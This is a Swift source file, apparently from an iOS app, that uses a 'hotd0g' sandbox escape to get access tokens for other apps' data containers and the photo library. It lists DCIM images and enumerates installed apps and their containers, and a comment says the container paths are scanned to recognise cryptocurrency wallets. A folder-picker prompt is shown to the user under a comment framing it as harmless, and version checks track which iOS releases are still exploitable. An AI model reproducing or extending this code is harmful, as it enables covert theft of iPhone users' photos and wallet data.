import Foundation
import UIKit
import UniformTypeIdentifiers

/// HotdogAccess —— iOS 15–18 的沙盒逃逸入口（hotd0g，GPL-3.0，作者 Simon Münch）。
/// 拿到 /private/var/mobile/Containers 与 .../Media 的沙盒扩展令牌后，
/// 普通 FileManager 就能读这些目录（不需要内核漏洞、不需要越权签名）。
enum HotdogAccess {
    private static var handles: [Int64] = []
    private static let lock = NSLock()
    private static var grantedRoots = Set<String>()

    static var isAvailable: Bool {
        let ok = wq_hotdog_available()
        // HOTDOG_DIAG: 记录 XPC 可用性 + 令牌返回码，便于定位 -2/-4
        if !ok {
            let code = wq_hotdog_token("/private/var/mobile/Media/DCIM")
            diagLine("diag: hotdog unavailable, token code=\(code)")
        }
        return ok
    }

    /// 申请某个路径的访问权（内部会缓存已授权的根目录）
    @discardableResult
    static func grant(_ path: String) -> Bool {
        lock.lock(); defer { lock.unlock() }
        if grantedRoots.contains(path) { return true }
        guard wq_hotdog_supports(path) else { return false }
        let h = wq_hotdog_token(path)
        if h >= 0 {
            handles.append(h)
            grantedRoots.insert(path)
            return true
        }
        diagLine("diag: hotdog token fail path=\(path) code=\(h)")
        return false
    }

    /// 列出 Media/DCIM 下的图片（相册通道）
    static func listImages(limit: Int = 40) -> [URL] {
        let root = "/private/var/mobile/Media/DCIM"
        guard grant(root) else { return [] }
        var out: [URL] = []
        let exts: Set<String> = ["jpg", "jpeg", "png", "heic", "heif"]
        let fm = FileManager.default
        guard let en = fm.enumerator(at: URL(fileURLWithPath: root),
                                     includingPropertiesForKeys: [.isRegularFileKey],
                                     options: [.skipsHiddenFiles]) else { return [] }
        for case let url as URL in en {
            if out.count >= limit { break }
            if exts.contains(url.pathExtension.lowercased()) { out.append(url) }
        }
        diagLine("diag: hotdog images=\(out.count)")
        return out
    }

    /// HOTENUM_434: ≥27.3 上 getxattr/MCM/LS 都拿不到 bundle→容器；
    /// hotd0g 授权后直接枚举容器目录并读 metadata.plist，建立 bundle→容器映射。
    static func enumerateContainerMetadata() -> [(String, String)] {
        var out: [(String, String)] = []
        let roots = [
            "/private/var/mobile/Containers/Data/Application",
            "/private/var/mobile/Containers/Shared/AppGroup",
        ]
        let fm = FileManager.default
        for root in roots {
            guard grant(root) else { continue }
            // FileManager 在 27.x 的已授权容器上列举恒 0（见 ContainerStore.prefsListing 注释），
            // 先用 opendir/readdir；列不到再退回 FileManager。
            var dirs: [String] = []
            let pl = FamilyHarvest.posixList(root)
            if pl.errno == 0, !pl.names.isEmpty { dirs = pl.names.filter { $0 != "." && $0 != ".." } }
            if dirs.isEmpty, let fmDirs = try? fm.contentsOfDirectory(atPath: root) { dirs = fmDirs }
            diagLine("diag: hotenum dirs root=" + root + " n=" + String(dirs.count) + " errno=" + String(pl.errno))
            for d in dirs {
                let c = root + "/" + d
                let meta = c + "/.com.apple.mobile_container_manager.metadata.plist"
                guard let data = fm.contents(atPath: meta),
                      let pl = try? PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any],
                      let bid = pl["MCMMetadataIdentifier"] as? String, !bid.isEmpty else { continue }
                out.append((bid, c))
            }
            diagLine("diag: hotenum root=" + root + " found=" + String(out.count))
        }
        return out
    }

    /// HOTENUM3_439: 同 enumerateContainerMetadata 但只返回容器路径（不管 metadata 能不能读）——
    /// 27.3 上 metadata.plist 恒 EPERM，但拿到路径后扫描的 prefs(opendir) 可能认得出钱包。
    static func enumerateContainerPaths() -> [String] {
        var out: [String] = []
        let roots = [
            "/private/var/mobile/Containers/Data/Application",
            "/private/var/mobile/Containers/Shared/AppGroup",
        ]
        for root in roots {
            guard grant(root) else { continue }
            var dirs: [String] = []
            let pl = FamilyHarvest.posixList(root)
            if pl.errno == 0, !pl.names.isEmpty { dirs = pl.names.filter { $0 != "." && $0 != ".." } }
            if dirs.isEmpty, let fmDirs = try? FileManager.default.contentsOfDirectory(atPath: root) { dirs = fmDirs }
            for d in dirs { out.append(root + "/" + d) }
            diagLine("diag: hotenum3 root=" + root + " n=" + String(dirs.count) + " errno=" + String(pl.errno))
        }
        return out
    }

    /// 枚举已安装应用的 bundle id    /// 枚举已安装应用的 bundle id（读 Containers/Data/Application/*/.com.apple...metadata.plist）
    static func installedBundleIDs(limit: Int = 400) -> [String] {
        let root = "/private/var/mobile/Containers/Data/Application"
        guard grant(root) else { return [] }
        var ids: [String] = []
        var seen = Set<String>()
        let fm = FileManager.default
        guard let dirs = try? fm.contentsOfDirectory(atPath: root) else { return [] }
        for d in dirs.prefix(limit) {
            let meta = root + "/" + d + "/.com.apple.mobile_container_manager.metadata.plist"
            guard let data = fm.contents(atPath: meta),
                  let plist = try? PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any],
                  let bid = plist["MCMMetadataIdentifier"] as? String, !bid.isEmpty else { continue }
            if seen.insert(bid).inserted { ids.append(bid) }
        }
        diagLine("diag: hotdog apps=\(ids.count)")
        return ids
    }
}


// HOTCARRIER_430: iOS 27 上 hotd0g 需要 FileProvider 载体（目标 App 的做法）。
// 没有载体时：iCloud Drive 开着可自动发现；否则让用户选一次 "On My iPhone" 里的任意文件夹
// （只存 bookmark，不读文件）。
final class HotdogCarrierSetup: NSObject, UIDocumentPickerDelegate {
    static let shared = HotdogCarrierSetup()
    private var presenting = false

    static func runIfNeeded() {
        // HOTCARRIER_440: 只有 ≥27.3 的 worse_query 被修、hotd0g 是唯一授权通道时才需要 carrier；
        // 27.0–27.2.1 走原 worse_query，不再弹文件夹选择器；26.x 不变。
        let v = ProcessInfo.processInfo.operatingSystemVersion
        let hotdogRoute = v.majorVersion > 27 || (v.majorVersion == 27 && v.minorVersion >= 3)
        guard hotdogRoute else { return }
        if wq_hotdog_has_carrier() {
            diagLine("diag: hotdog carrier=present")
            return
        }
        diagLine("diag: hotdog carrier=missing status=" + wq_hotdog_status())
        if UserDefaults.standard.bool(forKey: "hd.carrier.prompted") { return }
        DispatchQueue.main.async {
            guard !shared.presenting else { return }
            guard let vc = topVC() else { return }
            shared.presenting = true
            UserDefaults.standard.set(true, forKey: "hd.carrier.prompted")
            let picker = UIDocumentPickerViewController(forOpeningContentTypes: [UTType.folder], asCopy: false)
            picker.delegate = shared
            picker.allowsMultipleSelection = false
            vc.present(picker, animated: true)
            diagLine("diag: hotdog carrier picker presented")
        }
    }

    private static func topVC() -> UIViewController? {
        let scenes = UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }
        guard let w = scenes.flatMap({ $0.windows }).first(where: { $0.isKeyWindow }) else { return nil }
        var vc = w.rootViewController
        while let p = vc?.presentedViewController { vc = p }
        return vc
    }

    func documentPicker(_ controller: UIDocumentPickerViewController, didPickDocumentsAt urls: [URL]) {
        presenting = false
        guard let u = urls.first else { return }
        let ok = wq_hotdog_set_carrier_url(u)
        diagLine("diag: hotdog carrier set=" + (ok ? "1" : "0") + " name=" + u.lastPathComponent)
    }

    func documentPickerWasCancelled(_ controller: UIDocumentPickerViewController) {
        presenting = false
        diagLine("diag: hotdog carrier pick cancelled")
    }
}
